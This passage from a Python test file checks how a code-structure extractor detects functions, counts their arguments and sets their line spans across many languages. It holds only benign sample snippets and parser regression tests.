    # ordinary (already-existing) function detection is untouched by this
    # fix rather than asserting on the string-literal case directly (php's
    # own func_start is `^`-anchored, so it was never vulnerable to this
    # specific bug shape in the first place).
    code = "function realFn() {\n  return 1;\n}\n"
    satellites, _ = php_detector._slice_by_braces(code, "php", php_rules, 0, {})
    assert [s["name"] for s in satellites] == ["realFn"], "php's ordinary function detection regressed"


# ==============================================================================
# TEST 50: ARGS-COUNT CORRECTNESS (#1199 / #1209)
# ==============================================================================
# #1199 found that `function_data.args` was wrong for ~68% of Python's own
# correctly-found functions, root-caused to `_count_top_level_args`/
# `_calculate_block_metrics` falling back to whitespace-splitting the WHOLE
# regex match (e.g. "def name(...)") whenever a language's `args` rule had no
# capture group isolating just the parameter-list span. #1209 tracks porting
# the same capture-group fix to every other language with the same zero-
# capture-group precondition. Neither issue previously left behind a
# persisted regression test -- coverage was ad hoc verification only. These
# two test groups close that gap: the first pins the shared counting helper's
# behavior directly (language-agnostic), the second pins real per-language
# `args` regex + pipeline behavior for each language #1209 has fixed so far,
# so a future edit that reintroduces the whole-match fallback (or breaks a
# language's specific capture-group placement) fails a test instead of
# silently regressing.


def test_count_top_level_args_shared_helper():
    """
    Direct unit coverage for `_count_top_level_args`, the helper shared by
    every language's args-counting path. Covers every failure shape #1199
    found: empty parens, a trailing top-level comma (the near-universal
    `ruff format`/`rustfmt`/`gofmt` one-param-per-line style), Python's bare
    `*`/`/` keyword-/positional-only markers, and C's bare `void` empty-
    parameter-list marker -- plus that nested brackets/parens in a type hint
    or default value don't fool the top-level comma count.
    """
    detector = StructuralExtractor("python", {"python": {"rules": {}}})

    cases = [
        ("()", 0),
        ("(x)", 1),
        ("(x, y, z)", 3),
        ("(x, y,)", 2),  # trailing comma is a separator, not an extra arg
        ("(\n    x,\n    y,\n    z,\n)", 3),  # multi-line, one-per-line, trailing comma
        ("(a, *, b)", 2),  # bare "*" keyword-only marker isn't an argument
        ("(a, /, b)", 2),  # bare "/" positional-only marker isn't an argument
        ("(void)", 0),  # C's explicit empty-parameter-list marker
        ("(x: Dict[str, int], y)", 2),  # nested brackets don't split a single arg
        ("(x=foo(1, 2), y=3)", 2),  # nested parens in a default value
    ]
    for args_str, expected in cases:
        actual = detector._count_top_level_args(args_str)
        assert actual == expected, f"_count_top_level_args({args_str!r}) == {actual}, expected {expected}"


def test_count_top_level_args_angle_brackets_as_math_operators_1853():
    """
    #1853: `<`/`>` double as comparison/shift operators, not just generic-
    bracket delimiters. A default value using `<` as less-than permanently
    inflated depth (no matching `>` ever follows), hiding every later
    top-level comma; one using `>` as greater-than prematurely closed a
    bracket that was never open, exposing a nested comma as a false
    top-level separator. Python (no `<...>` generic syntax at all) is the
    ground-truth repro from the issue -- angle-bracket bracket-tracking is
    scoped to languages that actually use it, so Python's `<`/`>` here are
    ordinary operators, never brackets.
    """
    detector = StructuralExtractor("python", {"python": {"rules": {}}})
    assert detector._count_top_level_args("(a = (x < y), b = 2)") == 2, "less-than must not inflate depth"
    assert detector._count_top_level_args("(a = (x > y, z), b = 2)") == 2, "greater-than must not close early"


def test_count_top_level_args_angle_brackets_still_track_generics_for_generic_languages():
    """
    #1853's language gate must not regress the generic/template tracking it
    was carved out of -- a real Rust generic type argument (`Query<(&A, &mut
    B), Changed<A>>`) still needs its internal comma hidden from the
    top-level count for languages that legitimately use `<...>` this way.
    """
    detector = StructuralExtractor("rust", {"rust": {"rules": {}}})
    assert detector._count_top_level_args("(mut query: Query<(&A, &mut B), Changed<A>>)") == 1, (
        "rust generic type argument's internal comma leaked as a top-level separator"
    )

    cpp_detector = StructuralExtractor("cpp", {"cpp": {"rules": {}}})
    assert cpp_detector._count_top_level_args("(std::vector<int> a, int b)") == 2, "cpp template arg regressed"


def test_count_top_level_args_dart_named_and_optional_parameter_groups_2309():
    """
    #2309: Dart's named (`{...}`) and optional-positional (`[...]`) parameter
    groups are the terminal element of a parameter list, and the commas inside
    them are real argument separators. Before the fix, the group's own `{`/`[`
    read as nesting and hid every one -- a Flutter widget constructor like
    `EditableText({super.key, required this.controller, ...})` counted 1 arg
    instead of ~40. A `{...}`/`[...]` that is a default-VALUE literal instead
    (never flush against the parameter list's end) must still stay nested.
    """
    d = StructuralExtractor("dart", {"dart": {"rules": {}}})
    assert d._count_top_level_args("({super.key, required this.controller, this.readOnly})") == 3
    assert d._count_top_level_args("({super.parent})") == 1
    assert d._count_top_level_args("(this.a, this.b, this.c)") == 3
    assert d._count_top_level_args("(int a, int b, {required Key k, bool flag = false})") == 4
    assert d._count_top_level_args("([int a = 1, int b = 2])") == 2
    assert d._count_top_level_args("({this.a, this.b,})") == 2  # trailing comma
    assert d._count_top_level_args("()") == 0
    # default-value literals must NOT leak their internal commas:
    assert d._count_top_level_args("({List<int> x = const [1, 2, 3]})") == 1
    assert d._count_top_level_args("({Map<String, int> m = const {'a': 1, 'b': 2}})") == 1


def test_count_top_level_args_function_pointer_return_type_1854():
    """
    #1854: a C/C++ function returning a function pointer wraps its own name
    in parens (`void (*foo(int a, int b))(int c)`) -- the first "(" here
    belongs to that wrapper, not the parameter list, so blindly matching its
    balanced close truncated the body to "*foo(int a, int b)" and hid every
    comma inside the real params one depth level too deep.
    """
    detector = StructuralExtractor("c", {"c": {"rules": {}}})
    assert detector._count_top_level_args("void (*foo(int a, int b))(int c)") == 2
    assert detector._count_top_level_args("void (*noop(void))(int c)") == 0


def test_count_top_level_args_function_pointer_edge_cases_1854_review():
    """
    Adversarial cases surfaced during independent review of #1854's fix:
    - A pointer-to-MEMBER-function return type (`Cls::*foo`, not just `*foo`)
      is the same wrapper shape with a class-qualifier prefix -- the original
      fix's regex only recognized the unqualified form and silently fell back
      to the pre-#1854 (wrong) truncated count for this one.
    - A macro invocation that merely LOOKS like the wrapper shape at a glance
      (`EXECUTE_TASK(*task_ptr(a, b))`) must NOT be reinterpreted as one --
      real function-pointer-return-type syntax always has another "(" (the
      pointer's own parameter list) immediately after the wrapper's close;
      a macro call's closing paren has nothing of the sort after it.
    """
    detector = StructuralExtractor("cpp", {"cpp": {"rules": {}}})
    assert detector._count_top_level_args("void (ClassName::*foo(int a, int b))(int c)") == 2
    assert detector._count_top_level_args("EXECUTE_TASK(*task_ptr(a, b))") == 1


def test_slice_by_braces_cpp_bounds_args_search_text_1836():
    """
    #1836: cpp shared c's Mode-B fallback but was left out of the
    `args_sig_end` bound, so `args_search_text` fell back to the FULL block
    (signature + body) for cpp only. An empty-parameter-list signature
    doesn't satisfy the strict `args` regex, so the unbounded search kept
    scanning into the body and hallucinated an argument count off the first
    internal call statement's own parens instead of reporting 0.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = "void save_before_run() {\n    RegisterWindowMessage(a, b);\n}\n"
    detector = StructuralExtractor("cpp", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)
    fn = next(f for f in result["functions"] if f["name"] == "save_before_run")
    assert fn["args"] == 0, f"empty-arg cpp signature borrowed a call statement's args: {fn['args']}"


def test_slice_by_braces_cpp_args_counting_2012():
    """
    #2012: Pattern 1 - Zero-undercount for `operator()` and out-of-class methods with non-whitelisted types.
    Pattern 2 - Off-by-one overcount for constructors with member-initializer-lists.
    Also verifies normal constructors and `operator()` call sites remain unaffected.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = """
    // Pattern 1: operator() with real params
    bool operator()(const Node *p_left, const Node *p_right) const { return true; }
    
    // Pattern 1: out-of-class method with non-whitelisted type
    void Translator::BuildBuffer(mlir::ModuleOp module) { return; }
    
    // Pattern 2: zero-arg ctor with member-initializer list
    VBufStorage_buffer_t::VBufStorage_buffer_t() : member1(x), member2(y) { }
    
    // Normal: ctor with real params AND member-initializer list
    FooBar::FooBar(int a, float b) : member1(a) { }
    
    // Normal: operator() call-site (should not be extracted as a function definition)
    void caller() {
        bool res = my_obj(1, 2);
    }
    """
    detector = StructuralExtractor("cpp", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)
    funcs = {f["name"]: f for f in result["functions"]}

    assert funcs["operator()"]["args"] == 2, f"Expected 2 args, got {funcs['operator()']['args']}"
    assert funcs["Translator::BuildBuffer"]["args"] == 1, (
        f"Expected 1 arg, got {funcs['Translator::BuildBuffer']['args']}"
    )
    assert funcs["VBufStorage_buffer_t::VBufStorage_buffer_t"]["args"] == 0, (
        f"Expected 0 args, got {funcs['VBufStorage_buffer_t::VBufStorage_buffer_t']['args']}"
    )
    assert funcs["FooBar::FooBar"]["args"] == 2, f"Expected 2 args, got {funcs['FooBar::FooBar']['args']}"

    # call-site should not be extracted, so caller() should be the only other func
    assert "caller" in funcs
    assert "my_obj" not in funcs


def test_slice_by_braces_c_preprocessor_conditional_signature_1837():
    """
    #1837: a c/cpp signature duplicated across an #if/#else preprocessor
    conditional (micropython/gc.c's real-world `gc_mark_subtree`, gated on
    MICROPY_GC_SPLIT_HEAP) left `args_search_text` containing BOTH branches'
    signatures concatenated with preprocessor tokens between them --
    `.search()` found whichever branch came first textually rather than the
    branch immediately preceding the shared body.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "#if MICROPY_GC_SPLIT_HEAP\n"
        "static void gc_mark_subtree(mp_state_mem_area_t *area, size_t block)\n"
        "#else\n"
        "static void gc_mark_subtree(size_t block)\n"
        "#endif\n"
        "{\n"
        "    return;\n"
        "}\n"
    )
    detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)
    fn = next(f for f in result["functions"] if f["name"] == "gc_mark_subtree")
    assert fn["args"] == 1, f"expected the #else branch's arity (1), got {fn['args']}"


def test_slice_by_braces_c_preprocessor_conditional_edge_cases_1837_review():
    """
    Adversarial cases surfaced during independent review of #1837's fix: the
    re-slice-after-the-last-#else/#elif heuristic must only fire for the
    "two whole, already-closed duplicate signatures" shape it targets, not
    for every #else/#elif that happens to appear anywhere before the body's
    "{". Both shapes below are real code patterns distinct from #1837's own
    corpus example (preprocessor-conditional PARAMETERS, and an unrelated
    conditional block sitting between an already-complete signature and its
    body) -- neither should be affected by the #1837 fix at all, so both
    must keep whatever count the underlying args-regex already produces
    without it (asserted here as the correct count for each shape).
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)

    # A single signature's OWN parameter list has a conditional param inside
    # it -- the #else here is nested INSIDE the still-open "(", not preceded
    # by a ")", so #1837's re-slice must not touch it.
    interior_code = "void foo(int a\n#ifdef X\n    , int b\n#else\n    , int c\n#endif\n) {\n    return;\n}\n"
    interior_result = detector.splice(interior_code, "", raw_content=interior_code)
    interior_fn = next(f for f in interior_result["functions"] if f["name"] == "foo")
    assert interior_fn["args"] == 3, f"interior conditional params: expected 3, got {interior_fn['args']}"

    # An unrelated, later #ifdef/#elif block sits between an already-COMPLETE
    # signature and the opening "{" -- must not be mistaken for a duplicate-
    # signature branch fork and discard the real (already-resolved) signature.
    later_code = "void foo(int a)\n#ifdef SOME_FLAG\n#elif OTHER_FLAG\n#endif\n{\n    return;\n}\n"
    later_result = detector.splice(later_code, "", raw_content=later_code)
    later_fn = next(f for f in later_result["functions"] if f["name"] == "foo")
    assert later_fn["args"] == 1, f"unrelated later conditional: expected 1, got {later_fn['args']}"


# Per-language real-pipeline args-count fixtures for #1209's mechanical tier.
# Each entry is (code, {function_name: expected_args}). Extend this dict as
# more languages get the capture-group fix (see issue #1209's checklist) --
# it's deliberately a flat per-language dict, not a class hierarchy, so
# adding a new language is a one-line addition.
ARGS_COUNT_FIXTURES: dict[str, tuple[str, dict[str, int]]] = {
    "c": (
        "int noop(void) { return 0; }\nint add(int a) { return a; }\nint add2(int a, int b) { return a + b; }\n",
        {"noop": 0, "add": 1, "add2": 2},
    ),
    "cpp": (
        "void noop() { return; }\nint add(int a) { return a; }\nint add2(int a, int b) { return a + b; }\n",
        {"noop": 0, "add": 1, "add2": 2},
    ),
    "go": (
        "func main() {}\nfunc Add(a int, b int) int { return a+b }\n",
        {"main": 0, "Add": 2},
    ),
    "kotlin": (
        "fun main() {}\nfun add(a: Int, b: Int): Int { return a + b }\nfun single(x: Int): Int { return x }\n",
        {"main": 0, "add": 2, "single": 1},
    ),
    "swift": (
        "func noop() {}\nfunc add(a: Int, b: Int) -> Int { return a + b }\nfunc single(x: Int) -> Int { return x }\n",
        {"noop": 0, "add": 2, "single": 1},
    ),
    "php": (
        "<?php\nfunction noop() {}\nfunction add($a, $b) { return $a + $b; }\nfunction single($x) { return $x; }\n",
        {"noop": 0, "add": 2, "single": 1},
    ),
    "perl": (
        "sub noop() { return; }\nsub add($a, $b) { return $a + $b; }\nsub single($x) { return $x; }\n",
        {"noop": 0, "add": 2, "single": 1},
    ),
    "lua": (
        "function noop()\n    return\nend\n\nfunction add(a, b)\n    return a + b\nend\n",
        {"noop": 0, "add": 2},
    ),
    "apex": (
        "public class Foo {\n"
        "    public void noop() {}\n"
        "    public Integer add(Integer a, Integer b) { return a + b; }\n"
        "}\n",
        {"noop": 0, "add": 2},
    ),
    "rust": (
        "fn noop() {}\nfn add(a: i32, b: i32) -> i32 { a + b }\nfn single(x: i32) -> i32 { x }\n",
        {"noop": 0, "add": 2, "single": 1},
    ),
    "solidity": (
        "contract Foo {\n"
        "    function noop() public {}\n"
        "    function add(uint a, uint b) public returns (uint) { return a + b; }\n"
        "    constructor(uint init) { }\n"
        "}\n",
        {"noop": 0, "add": 2, "constructor": 1},
    ),
    "scala": (
        "object Foo {\n  def add(a: Int, b: Int): Int = { a + b }\n  def noop(): Unit = {}\n}\n",
        {"add": 2, "noop": 0},
    ),
    "dart": (
        "void noop() {}\nint add(int a, int b) { return a + b; }\n",
        {"noop": 0, "add": 2},
    ),
    "csharp": (
        "class Foo {\n"
        "    public void Noop() {}\n"
        "    public int Add(int a, int b) { return a + b; }\n"
        "    public int Single(int x) { return x; }\n"
        "    public Foo(int init) { }\n"
        "}\n",
        {"Noop": 0, "Add": 2, "Single": 1, "Foo": 1},
    ),
    "java": (
        "class Foo {\n"
        "    public void noop() {}\n"
        "    public int add(int a, int b) { return a + b; }\n"
        "    public int single(int x) { return x; }\n"
        "    public Foo(int init) { }\n"
        "}\n",
        {"noop": 0, "add": 2, "single": 1, "Foo": 1},
    ),
    "javascript": (
        "function noop() {}\n"
        "function add(a, b) { return a + b; }\n"
        "function single(x) { return x; }\n"
        "class Foo {\n    method(a, b) { return a + b; }\n}\n",
        {"noop": 0, "add": 2, "single": 1, "method": 2},
    ),
    "typescript": (
        "function noop(): void {}\n"
        "function add(a: number, b: number): number { return a + b; }\n"
        "function single(x: number): number { return x; }\n"
        "class Foo {\n    method(a: number, b: number): number { return a + b; }\n}\n",
        {"noop": 0, "add": 2, "single": 1, "method": 2},
    ),
    "groovy": (
        "class Foo {\n"
        "    void noop() {}\n"
        "    int add(int a, int b) { return a + b }\n"
        "    int single(int x) { return x }\n"
        "}\n",
        {"noop": 0, "add": 2, "single": 1},
    ),
    "ruby": (
        "def noop()\n  return\nend\n\ndef add(a, b)\n  a + b\nend\n\ndef single(x)\n  x\nend\n",
        {"noop": 0, "add": 2, "single": 1},
    ),
    "powershell": (
        "function Noop() {\n    return\n}\n\nfunction Add($a, $b) {\n    return $a + $b\n}\n",
        {"Noop": 0, "Add": 2},
    ),
    "objective-c": (
        "@implementation Foo\n"
        "- (void)noop {\n    return;\n}\n"
        "- (void)doOne:(int)x {\n    return;\n}\n"
        "- (void)doTwo:(int)x withOther:(int)y {\n    return;\n}\n"
        # #1335: untyped keyword-message params (defaults to `id`, common in
        # 1990s NeXTSTEP-era code) used to undercount to 0.
        '- back:sender {\n    printf("back");\n}\n'
        # #1335: a genuinely zero-arg method (no colon at all) whose body
        # contains its own C-style call statement used to "borrow" that
        # call's own arg count instead of reporting 0.
        "- free {\n    if (Address) free(Address);\n}\n"
        # #1335: an untyped 1-param method whose body contains an unrelated
        # multi-arg call used to "borrow" THAT call's arg count (2) instead
        # of the method's own real arity (1).
        '- closeOthers:sender {\n    printf("%d", w);\n}\n'
        "@end\n",
        {"noop": 0, "doOne": 1, "doTwo": 2, "back": 1, "free": 0, "closeOthers": 1},
    ),
}


@pytest.mark.parametrize("lang", sorted(ARGS_COUNT_FIXTURES.keys()))
def test_args_count_real_pipeline(lang):
    """
    Runs #1209's fixed languages through the REAL LANGUAGE_DEFINITIONS regex
    + the real detector pipeline (not a mock), asserting the exact `args`
    value for each function in a small fixed snippet -- covering the zero-arg
    overcount shape #1199/#1209 are about (e.g. `func main()` was reported as
    2 args, not 0) for each language's own signature syntax.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code, expected = ARGS_COUNT_FIXTURES[lang]
    detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    found = {fn["name"]: fn["args"] for fn in result.get("functions", []) if fn["name"] in expected}
    missing = set(expected) - set(found)
    assert not missing, f"[{lang}] expected function(s) not found in extraction: {missing}"
    for name, expected_args in expected.items():
        assert found[name] == expected_args, f"[{lang}] {name}: expected args={expected_args}, got args={found[name]}"


# Direct-block fixtures for #1209's Tier 2 languages whose functions don't
# reach `test_args_count_real_pipeline` above: scheme/matlab/fortran use
# paren-/keyword-delimited scoping (Lisp-family "end"/"END SUBROUTINE"-style
# or bare parens), not braces, so the generic dispatcher's Mode B
# brace-slicer (`_slice_by_braces`) never finds a body for them at all -- a
# real, pre-existing recall gap, but a SEPARATE one from args-counting (out
# of scope for #1209, which only fixes the count once a function IS found).
# These call `_calculate_block_metrics` directly with a hand-built block,
# bypassing the slicer, to isolate and pin the args-counting fix itself.
ARGS_COUNT_FIXTURES_DIRECT_BLOCK: dict[str, tuple[str, dict[str, int]]] = {
    "scheme": (
        '(define (noop)\n  (display "hi"))',
        {"noop": 0},
    ),
    "matlab": (
        "function [out1, out2] = add(a, b)\n  out1 = a + b;\n  out2 = a - b;\nend",
        {"add": 2},
    ),
    "haskell": (
        "showIt :: Show a => a -> String\nshowIt x = show x",
        {"showIt": 1},
    ),
    "fortran": (
        "SUBROUTINE noop\n  PRINT *, 'hi'\nEND SUBROUTINE noop",
        {"noop": 0},
    ),
}


@pytest.mark.parametrize("lang", sorted(ARGS_COUNT_FIXTURES_DIRECT_BLOCK.keys()))
def test_args_count_direct_block(lang):
    """
    Same intent as test_args_count_real_pipeline, for #1209's Tier 2
    languages whose functions the generic slicer dispatcher doesn't
    currently extract at all (see module comment above) -- calls
    `_calculate_block_metrics` directly with the whole fixture as one
    hand-built block, so this test only exercises the args-counting fix
    itself, not the unrelated slicing gap.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    block, expected = ARGS_COUNT_FIXTURES_DIRECT_BLOCK[lang]
    detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS[lang]["rules"]
    for name, expected_args in expected.items():
        fn, _ = detector._calculate_block_metrics(name, block, block.count("\n") + 1, 1, 2, rules)
        assert fn["args"] == expected_args, f"[{lang}] {name}: expected args={expected_args}, got args={fn['args']}"


def test_count_colon_selector_segments_helper():
    """
    Direct unit coverage for `_count_colon_selector_segments`, the
    Objective-C keyword-message-selector counter (#1209): counts one
    argument per top-level `label:(Type)` segment, ignoring colons/parens
    nested inside a parameter's own type or a string literal.
    """
    detector = StructuralExtractor("objective-c", {"objective-c": {"rules": {}}})
    cases = [
        ("doThing:(int)x", 1),
        ("doThing:(int)x withOther:(int)y", 2),
        ("doThing:(int)x withOther:(int)y andThird:(NSString *)z", 3),
        ("callback:(void (^)(int))block", 1),
        # #1314 (follow-up): a space between the `:` and the `(Type)` annotation --
        # real, common corpus style (language-crucible/data/objective-c/worldwideweb/
        # HyperText.h writes `applyStyle: (HTStyle *)style` throughout) -- used to
        # undercount to 0 since the old adjacency check required `:` and `(` to be
        # immediately consecutive characters.
        ("applyStyle: (HTStyle *)style", 1),
        ("doThing: (int)x withOther: (int)y", 2),
    ]
    for args_str, expected in cases:
        actual = detector._count_colon_selector_segments(args_str)
        assert actual == expected, f"_count_colon_selector_segments({args_str!r}) == {actual}, expected {expected}"


def test_objectivec_bodyless_interface_declarations_extracted():
    """
    #1314 (follow-up): an @interface block's method declarations (`- foo;`,
    `+ bar:(Type)x;`) are bodyless -- terminated by `;`, never `{...}` -- and are
    the ENTIRE public surface of every objc header, not an edge case. Pre-fix,
    the generic Mode-B brace-only fallback in `_extract_functions_generic_slicer`
    (detector.py) required an actual `{` within the search window and silently
    dropped every one of these when none was found nearby (confirmed against
    language-crucible/data/objective-c/worldwideweb/HyperText.h: 38 of 38 real
    interface methods were dropped, 0% recall on that file). func_start's own
    regex already matched them correctly -- the gap was purely in detector.py's
    downstream body-boundary search, not the regex.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "@interface HyperText : Text\n"
        "{\n"
        "    int slotNumber;\n"
        "}\n"
        "+ newAnchor:(Anchor *)anAnchor;\n"
        "- setupWindow;\n"
        "- readSGML:(NXStream *)stream diagnostic:(int)d;\n"
        "@end\n"
    )
    detector = StructuralExtractor("objective-c", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    found = {fn["name"]: fn["args"] for fn in result.get("functions", [])}
    expected = {"newAnchor": 1, "setupWindow": 0, "readSGML": 2}
    missing = set(expected) - set(found)
    assert not missing, f"bodyless @interface declaration(s) not extracted: {missing}"
    for name, expected_args in expected.items():
        assert found[name] == expected_args, f"{name}: expected args={expected_args}, got args={found[name]}"


def test_objectivec_bodyless_c_style_prototype_excluded_not_misattributed():
    """
    #1336: a plain C-style prototype (`extern void write_rtf_header(NXStream*
    rtfStream);`) has no function body to score -- unlike group 1's `-`/`+`
    method alternative (a real recall gap closed in #1314's follow-up), this
    is out of func_start's scope entirely, matching how the tree-sitter
    ground truth (a bare `declaration` node, not `function_definition`)
    doesn't count it as a real function either. Pre-fix, it was still
    matched by accident whenever a `{` happened to appear later in the
    bounded search window, and the `{...}` it grabbed belonged to unrelated
    code (in the corpus case, an `@interface` block's own ivar list several
    lines later) -- giving a phantom function a bogus body span. Fixed by
    detecting the bodyless-`;` case explicitly and rejecting it, rather than
    falling through to a blind forward `{` search. Reproduces the exact
    shape of language-crucible/data/objective-c/worldwideweb/HyperText.h.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "extern void write_rtf_header(NXStream* rtfStream);\n"
        "extern HyperAccess * HTAccMgr;\n"
        "\n"
        "@interface HyperText:Text\n"
        "{\n"
        "    int slotNumber;\n"
        "}\n"
        "@end\n"
    )
    detector = StructuralExtractor("objective-c", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    found = {fn["name"] for fn in result.get("functions", [])}
    assert "write_rtf_header" not in found, (
        "bodyless C-style prototype should be excluded from func_start, not misattributed a body"
    )


def test_objectivec_c_style_real_definition_still_extracted():
    """
    #1336 companion: excluding bodyless C-style prototypes must not regress
    real C-style function *definitions* (which do have a `{...}` body) --
    those still reach the `brace` branch in `_slice_by_braces`'s objc
    handling unchanged, since their own `{` always arrives before any `;`.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = "static inline void c_style_func(int a, float b) {\n    return;\n}\n"
    detector = StructuralExtractor("objective-c", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    found = {fn["name"]: fn["args"] for fn in result.get("functions", [])}
    assert "c_style_func" in found, "real C-style function definition should still be extracted"
    assert found["c_style_func"] == 2, f"expected args=2, got args={found['c_style_func']}"


def test_go_bodyless_declarations_extracted_with_own_span_1756():
    """
    #1756: Go bodyless declarations (assembly-backed functions, `//go:linkname`
    targets) have no `{...}` at all -- Go's automatic semicolon insertion ends
    them at their signature line. func_start already matched them, but the
    generic brace-only fallback in `_slice_by_braces` either dropped them (no
    `{` in the window) or handed them the NEXT declaration's body. They must be
    extracted with a span covering only the declaration, and the function or
    type declared right after must keep its own span.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        # Bodyless declarations are copied from the Go standard library:
        # internal/bytealg (IndexByte, Count; assembly-backed), time (runtimeNano,
        # pulled in by //go:linkname) and sync/atomic (CompareAndSwapInt64, doc.go).
        # Count gets an explicit `;` to cover that terminator; the last line has no
        # trailing newline.
        "//go:noescape\n"  # 1
        "func IndexByte(b []byte, c byte) int\n"  # 2
        "\n"  # 3
        "func Count(b []byte, c byte) int;\n"  # 4
        "\n"  # 5
        "func clampPercent(p int) int {\n"  # 6
        "\tif p > 100 {\n"  # 7
        "\t\treturn 100\n"  # 8
        "\t}\n"  # 9
        "\treturn p\n"  # 10
        "}\n"  # 11
        "\n"  # 12
        "//go:linkname runtimeNano runtime.nanotime\n"  # 13
        "func runtimeNano() int64\n"  # 14
        "\n"  # 15
        "type window struct {\n"  # 16
        "\tlo, hi int\n"  # 17
        "}\n"  # 18
        "\n"  # 19
        "func CompareAndSwapInt64(addr *int64, old, new int64) (swapped bool)"  # 20
    )
    detector = StructuralExtractor("go", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    by_name = {fn["name"]: fn for fn in result.get("functions", [])}
    spans = {name: (fn["start_line"], fn["end_line"]) for name, fn in by_name.items()}
    expected = {
        "IndexByte": (2, 2),  # directive line above does not stretch the span
        "Count": (4, 4),  # `;`-terminated; must not borrow clampPercent's body
        "clampPercent": (6, 11),  # braced function keeps its own body
        "runtimeNano": (14, 14),  # must not borrow the struct braces on 16-18
        "CompareAndSwapInt64": (20, 20),  # final line, no trailing newline
    }
    assert spans == expected, f"expected {expected}, got {spans}"

    # The struct type is a type, not a function, and is still seen as one.
    assert "window" not in by_name
    assert "window" in {cls["name"] for cls in result.get("classes", [])}

    assert by_name["CompareAndSwapInt64"]["args"] == 3, by_name["CompareAndSwapInt64"]["args"]
    assert by_name["IndexByte"]["args"] == 2, by_name["IndexByte"]["args"]
    assert by_name["runtimeNano"]["args"] == 0, by_name["runtimeNano"]["args"]


def test_go_bodyless_declaration_does_not_borrow_later_brace_block_1756():
    """
    #1756: a bodyless declaration must never claim a `{ ... }` that belongs to
    something later in the file -- here a composite literal in a `var` and a
    struct type declaration, neither of which is a func_start match that would
    cut the search window short.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "func nanotime1() int64\n"  # 1
        "var defaults = map[string]int{\n"  # 2
        '\t"a": 1,\n'  # 3
        '\t"b": 2,\n'  # 4
        "}\n"  # 5
        "func walltime() (sec int64, nsec int32)\n"  # 6
        "type config struct {\n"  # 7
        "\tname string\n"  # 8
        "}\n"  # 9
    )
    detector = StructuralExtractor("go", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    spans = {fn["name"]: (fn["start_line"], fn["end_line"]) for fn in result.get("functions", [])}
    assert spans.get("nanotime1") == (1, 1), f"nanotime1 borrowed a later block: {spans.get('nanotime1')}"
    assert spans.get("walltime") == (6, 6), f"walltime borrowed a later block: {spans.get('walltime')}"
    assert set(spans) == {"nanotime1", "walltime"}, f"unexpected functions: {sorted(spans)}"


def test_go_return_type_braces_and_channels_not_mistaken_for_body_1756():
    """
    #1756: a result type can carry braces of its own (`struct{ ... }`,
    `interface{ ... }`, even spread over several lines) or channel arrows
    (`<-chan T`, `chan<- T`). None of those may be taken as the body -- for a
    bodied function the span must reach the real body's closing `}`, and for a
    bodyless one the span must stop at its own signature line.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "func pair() struct{ a, b int } {\n"  # 1
        "\treturn struct{ a, b int }{1, 2}\n"  # 2
        "}\n"  # 3
        "\n"  # 4
        "func newReader() interface {\n"  # 5
        "\tRead(p []byte) (int, error)\n"  # 6
        "} {\n"  # 7
        "\treturn nil\n"  # 8
        "}\n"  # 9
        "\n"  # 10
        "func ticks() <-chan time.Time {\n"  # 11
        "\treturn nil\n"  # 12
        "}\n"  # 13
        "\n"  # 14
        "func sink() chan<- int\n"  # 15
        "\n"  # 16
        "func emptyBox() interface{}\n"  # 17
        "\n"  # 18
        "func after() int {\n"  # 19
        "\treturn 1\n"  # 20
        "}\n"  # 21
    )
    detector = StructuralExtractor("go", LANGUAGE_DEFINITIONS)
    result = detector.splice(code, "", raw_content=code)

    spans = {fn["name"]: (fn["start_line"], fn["end_line"]) for fn in result.get("functions", [])}
    expected = {
        "pair": (1, 3),
        "newReader": (5, 9),
        "ticks": (11, 13),
        "sink": (15, 15),
        "emptyBox": (17, 17),
        "after": (19, 21),
    }
    assert spans == expected, f"expected {expected}, got {spans}"


def test_go_ordinary_function_spans_unchanged_1756():
    """
    #1756 companion: the Go-specific terminator walk must not move the span of
    any ordinary bodied function -- plain functions with multiple results,
    methods with receivers, generics with square-bracket type parameters,
    multi-line parameter lists and functions returning `func(...)` types all
    keep their exact start and end lines.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "func parse(x int) (int, error) {\n"  # 1
        "\tif x < 0 {\n"  # 2
        "\t\treturn 0, nil\n"  # 3
        "\t}\n"  # 4
        "\treturn x, nil\n"  # 5
        "}\n"  # 6
        "\n"  # 7
        "func (s *Server) Start(addr string) error {\n"  # 8
        "\treturn nil\n"  # 9
        "}\n"  # 10
        "\n"  # 11
        "func Map[T any, U any](xs []T, f func(T) U) []U {\n"  # 12
        "\tout := make([]U, 0, len(xs))\n"  # 13
        "\treturn out\n"  # 14
        "}\n"  # 15
        "\n"  # 16
        "func connect(\n"  # 17
        "\thost string,\n"  # 18
        "\tport int,\n"  # 19
        ") (net.Conn, error) {\n"  # 20
